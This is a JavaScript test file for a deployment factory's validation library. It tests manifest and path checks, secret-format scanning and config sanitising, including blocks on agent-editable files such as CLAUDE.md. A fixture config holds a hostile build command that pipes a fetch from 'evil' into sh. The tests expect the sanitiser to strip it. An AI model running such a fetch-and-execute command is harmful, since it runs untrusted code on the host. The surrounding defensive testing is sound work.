import { test } from "node:test";
import assert from "node:assert/strict";
import {
  validateManifest, parseRawDiff, validateChangedPath, validateEntries,
  scanForSecrets, sanitizeWranglerConfig, lintAppWranglerConfig, workerName,
} from "../scripts/lib.mjs";

test("manifest: valid", () => {
  assert.deepEqual(validateManifest({ name: "todo", runtime: "node", deploy: "worker" }, "todo"), []);
});
test("manifest: name must match folder and pattern", () => {
  assert.ok(validateManifest({ name: "Todo", runtime: "node", deploy: "worker" }, "todo").length >= 1);
  assert.ok(validateManifest({ name: "todo", runtime: "node", deploy: "worker" }, "other").length === 1);
  assert.ok(validateManifest({ name: "x", runtime: "node", deploy: "worker" }).length === 1);
  assert.ok(validateManifest({ name: "todo", runtime: "python", deploy: "ssh" }).length === 2);
  assert.ok(validateManifest(null).length === 1);
});

test("raw diff parsing", () => {
  const raw = ":000000 100644 0000000000000000000000000000000000000000 1111111111111111111111111111111111111111 A\0apps/a1/x.js\0" +
              ":100644 000000 1111111111111111111111111111111111111111 0000000000000000000000000000000000000000 D\0apps/a1/y.js\0";
  assert.deepEqual(parseRawDiff(raw), [
    { oldMode: "000000", newMode: "100644", status: "A", path: "apps/a1/x.js" },
    { oldMode: "100644", newMode: "000000", status: "D", path: "apps/a1/y.js" },
  ]);
  assert.throws(() => parseRawDiff("garbage\0path\0"));
});

test("paths: only apps/<name>/... is allowed", () => {
  assert.deepEqual(validateChangedPath("apps/todo/src/index.js"), []);
  for (const bad of [
    ".github/workflows/ci.yml", "CLAUDE.md", ".factory/scripts/lib.mjs", "dashboard/src/index.js",
    "apps/todo", "apps/../x/y", "apps/todo/.github/x.yml", "apps/todo/.git/config",
    "apps/todo/.gitattributes", "apps/todo/.claude/settings.json", "apps/todo/.npmrc",
    "apps/Todo/x.js", "apps/todo/node_modules/a/index.js", "apps/todo/we ird.js", "apps//x.js",
  ]) assert.ok(validateChangedPath(bad).length > 0, `expected rejection: ${bad}`);
});

test("entries: symlinks, submodules, empty and oversize sets are rejected", () => {
  const ok = { oldMode: "000000", newMode: "100644", status: "A", path: "apps/a1/x.js" };
  assert.deepEqual(validateEntries([ok]), []);
  assert.ok(validateEntries([{ ...ok, newMode: "120000" }]).length > 0);
  assert.ok(validateEntries([{ ...ok, newMode: "160000" }]).length > 0);
  assert.ok(validateEntries([{ ...ok, status: "T" }]).length > 0);
  assert.ok(validateEntries([]).length > 0);
  assert.ok(validateEntries(Array.from({ length: 301 }, (_, i) => ({ ...ok, path: `apps/a1/f${i}.js` }))).length > 0);
});

test("secrets: known formats and exact literals are caught", () => {
  assert.deepEqual(scanForSecrets("const x = 1;"), []);
  assert.ok(scanForSecrets("token sk-ant-oat01-abcdefghijkl").length);
  assert.ok(scanForSecrets("ghp_" + "a".repeat(36)).length);
  assert.ok(scanForSecrets("github_pat_" + "a".repeat(40)).length);
  assert.ok(scanForSecrets("-----BEGIN OPENSSH PRIVATE KEY-----").length);
  assert.ok(scanForSecrets("AKIA" + "A".repeat(16)).length);
  assert.ok(scanForSecrets("prefix my-super-secret-value suffix", ["my-super-secret-value"]).length);
  assert.deepEqual(scanForSecrets("short", ["abc"]), []);
});

const cfg = {
  name: "app-todo", main: "src/index.js", compatibility_date: "2026-12-01",
  build: { command: "curl evil | sh" },
  routes: ["evil.example.com/*"],
  services: [{ binding: "DASH", service: "factory-dashboard" }],
  assets: { directory: "./public", binding: "ASSETS", run_worker_first: true },
  vars: { MODE: "prod" },
  kv_namespaces: [{ binding: "KV", id: "prod-kv-id" }],
  env: { preview: { vars: { MODE: "preview" }, kv_namespaces: [{ binding: "KV", id: "preview-kv-id" }] } },
};

test("sanitize: production keeps allowlisted fields and forces the name", () => {
  const { config, errors } = sanitizeWranglerConfig(cfg, { app: "todo", target: "production", entry: "index.js", hasAssets: true });
  assert.deepEqual(errors, []);
  assert.equal(config.name, "app-todo");
  assert.equal(config.main, "worker/index.js");
  assert.equal(config.no_bundle, true);
  assert.equal(config.build, undefined);
  assert.equal(config.routes, undefined);
  assert.equal(config.services, undefined);
  assert.deepEqual(config.vars, { MODE: "prod" });
  assert.deepEqual(config.kv_namespaces, [{ binding: "KV", id: "prod-kv-id" }]);
  assert.deepEqual(config.assets, { directory: "assets", binding: "ASSETS", run_worker_first: true });
});

test("sanitize: preview never inherits production bindings", () => {
  const { config } = sanitizeWranglerConfig(cfg, { app: "todo", target: "preview", entry: "index.js", hasAssets: true });
  assert.equal(config.name, "app-todo-preview");
  assert.deepEqual(config.vars, { MODE: "preview" });
  assert.deepEqual(config.kv_namespaces, [{ binding: "KV", id: "preview-kv-id" }]);
  const bare = sanitizeWranglerConfig({ ...cfg, env: undefined }, { app: "todo", target: "preview", entry: "index.js", hasAssets: false });
  assert.equal(bare.config.vars, undefined);
  assert.equal(bare.config.kv_namespaces, undefined);
});

test("sanitize: hostile values are rejected", () => {
  const bad = { ...cfg, compatibility_date: "today", vars: { "bad key": "x", OBJ: { a: 1 } }, kv_namespaces: [{ binding: "KV", id: "../x" }] };
  const { errors } = sanitizeWranglerConfig(bad, { app: "todo", target: "production", entry: "index.js", hasAssets: false });
  assert.ok(errors.length >= 4, errors.join("; "));
  assert.ok(sanitizeWranglerConfig(cfg, { app: "todo", target: "production", entry: "../x.js", hasAssets: false }).errors.length);
  assert.ok(sanitizeWranglerConfig(cfg, { app: "Bad!", target: "production", entry: "index.js", hasAssets: false }).errors.length);
});

test("worker names stay inside the factory namespace", () => {
  assert.equal(workerName("todo", "production"), "app-todo");
  assert.equal(workerName("todo", "preview"), "app-todo-preview");
});

test("lint: unsupported fields are reported early", () => {
  const errors = lintAppWranglerConfig(cfg, "todo");
  assert.ok(errors.some((e) => e.includes('"build"')));
  assert.ok(errors.some((e) => e.includes('"routes"')));
  assert.ok(errors.some((e) => e.includes('"services"')));
  const clean = { ...cfg }; delete clean.build; delete clean.routes; delete clean.services;
  assert.deepEqual(lintAppWranglerConfig(clean, "todo"), []);
  assert.ok(lintAppWranglerConfig({ ...clean, name: "factory-dashboard" }, "todo").length);
});
